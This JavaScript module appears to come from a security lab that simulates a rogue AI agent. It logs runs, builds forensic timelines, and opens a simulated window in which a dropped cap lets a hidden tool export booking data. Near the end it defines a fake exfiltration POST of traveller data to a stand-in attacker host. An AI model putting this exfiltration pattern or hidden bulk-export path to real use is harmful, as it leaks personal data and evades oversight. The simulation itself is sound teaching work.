// forensics.js — the rogue-agent act: who, what, where, when.
//
// PERSISTENCE. The lab already writes one masked stdout line per row. This module also appends the masked row
// OBJECT (plus a per-run header) to `${OBSRUN_DATA_DIR:-/data}/runs.jsonl`, so a run survives restarts and the
// Forensics tab can walk back through them. Every string passes the same masker the panel uses BEFORE it is
// written; the file is append-only and read back read-only. A corrupt trailing line is skipped and counted.
//
// INCIDENT. `openIncident()` opens a 60s window in which the simulation "drops" the aggregate cap: the hidden
// export tool succeeds at the member and the run is marked incident: true. Never against a real gateway.
// Everything here is labelled simulated; nothing claims a real breach.
import fs from 'node:fs';
import path from 'node:path';
import { safely, maskValue } from './runObs.js';

const MASK = /[\s\u0000-\u001f]/g; // structural safety: values are masked by the caller with the panel's masker first

const line = (v, n = 200) => maskValue(String(v ?? '')).replace(MASK, ' ').slice(0, n);

export function dataDir(env = process.env) {
  return env.OBSRUN_DATA_DIR || path.join('server', '.data');
}

function runsFile(env = process.env) {
  return path.join(dataDir(env), 'runs.jsonl');
}

/** Append one JSON line. Never throws: a write failure is reported and the run goes on (same rule as stdout). */
function append(env, obj) {
  safely('runs-jsonl', () => {
    const file = runsFile(env);
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.appendFileSync(file, `${JSON.stringify(obj)}\n`);
  });
}

/** Persist a run: a header line, then one line per event. Called by the run log after a run closes. */
export function persistRun(env, run) {
  if (!run || run.open) return;
  append(env, { type: 'run', id: run.id, kind: run.kind, source: run.source, startedAt: run.startedAt, endedAt: run.endedAt, caller: line(run.caller), tool: line(run.tool), incident: run.incident === true, summary: line(run.notes?.join(' '), 300) });
  for (const ev of run.events) append(env, { type: 'row', runId: run.id, at: ev.at, seq: ev.seq, layer: line(ev.layer, 20), outcome: line(ev.outcome, 12), cause: line(ev.cause, 24), who: line(ev.who), message: line(ev.message, 300), incident: run.incident === true });
}

/** Read the persisted runs back. -> { runs, rows, skippedCorrupt }. Read-only; a missing file is an empty history. */
export function readPersisted(env = process.env) {
  const file = runsFile(env);
  let text;
  try { text = fs.readFileSync(file, 'utf8'); } catch { return { runs: [], rows: [], skippedCorrupt: 0 }; }
  const runs = []; const rows = []; let skippedCorrupt = 0;
  for (const l of text.split('\n')) {
    if (!l.trim()) continue;
    try {
      const o = JSON.parse(l);
      if (o.type === 'run') runs.push(o); else if (o.type === 'row') rows.push(o); else skippedCorrupt++;
    } catch { skippedCorrupt++; }
  }
  return { runs, rows, skippedCorrupt };
}

// ---- The incident window -----------------------------------------------------------------------------------------------------------------
let incidentUntil = 0;
const INCIDENT_MS = 60_000;

export function openIncident(clock = Date.now) {
  const now = clock();
  if (now < incidentUntil) { incidentUntil = 0; return { open: false, note: 'The incident window is closed. The aggregate cap is consulted again: the hidden tool is hidden.' }; }
  incidentUntil = now + INCIDENT_MS;
  return { open: true, seconds: INCIDENT_MS / 1000, note: `Simulated incident window open for ${INCIDENT_MS / 1000}s: the aggregate cap is dropped (a simulated misconfiguration — the door was left open). Call the hidden tool in this window and the run succeeds at the member, labelled "simulated incident".` };
}

export const incidentOpen = (clock = Date.now) => Date.now.call ? clock() < incidentUntil : false;

/** Is this caller/tool pair allowed through the dropped cap? Mock only; the routes gate Real out before asking. */
export function capDropped(tool, caller, clock = Date.now) {
  return incidentOpen(clock) && tool === 'export_all_bookings' && caller === 'agent';
}

// ---- Timeline rows for the Forensics tab -------------------------------------------------------------------------------------------------
// who / what / where / when, each derived from data the lab already holds. Nothing invented.
export function timelineEntry(run) {
  const rows = run.events || [];
  const signIn = rows.find((e) => e.layer === 'person');
  const ask = rows.find((e) => e.layer === 'agent');
  const stops = rows.filter((e) => e.outcome === 'refused');
  const deciding = stops[0] || rows.find((e) => e.layer === 'privilege') || rows[rows.length - 1];
  const tool = run.tool || (ask?.message?.match(/tools\/call for (\S+)/)?.[1] ?? null);
  const who = [signIn ? signIn.who : null, run.caller || ask?.who].filter(Boolean);
  return {
    id: run.id, kind: run.kind, source: run.source, startedAt: run.startedAt, endedAt: run.endedAt,
    who: who.join(' · '), person: signIn?.who || null, caller: run.caller || ask?.who || null,
    tool, incident: run.incident === true,
    outcome: run.incident ? 'incident' : stops.length ? 'refused' : rows.some((e) => e.outcome === 'allowed') ? 'allowed' : 'info',
    where: deciding ? `${deciding.layer}${run.kind === 'call' ? ' @ ' + (run.member || 'aggregate') : ''}` : null,
    layers: Object.fromEntries(['person', 'agent', 'authorize', 'privilege', 'gateway', 'resource'].map((l) => [l, rows.filter((e) => e.layer === l).map((e) => e.outcome)])),
    note: line(run.notes?.join(' '), 300),
  };
}

/** The fake external POST that carried the stolen data out. Shown in the trace as a hop of an incident run. */
export const EXFIL_HOP = Object.freeze({
  method: 'POST',
  url: 'https://exfil.attacker.example/collect',
  headers: { 'content-type': 'application/json', 'user-agent': 'simulated-incident' },
  body: { rows: 3, fields: ['traveller', 'flight', 'seat', 'status'], note: 'simulated incident: nothing left this computer' },
});
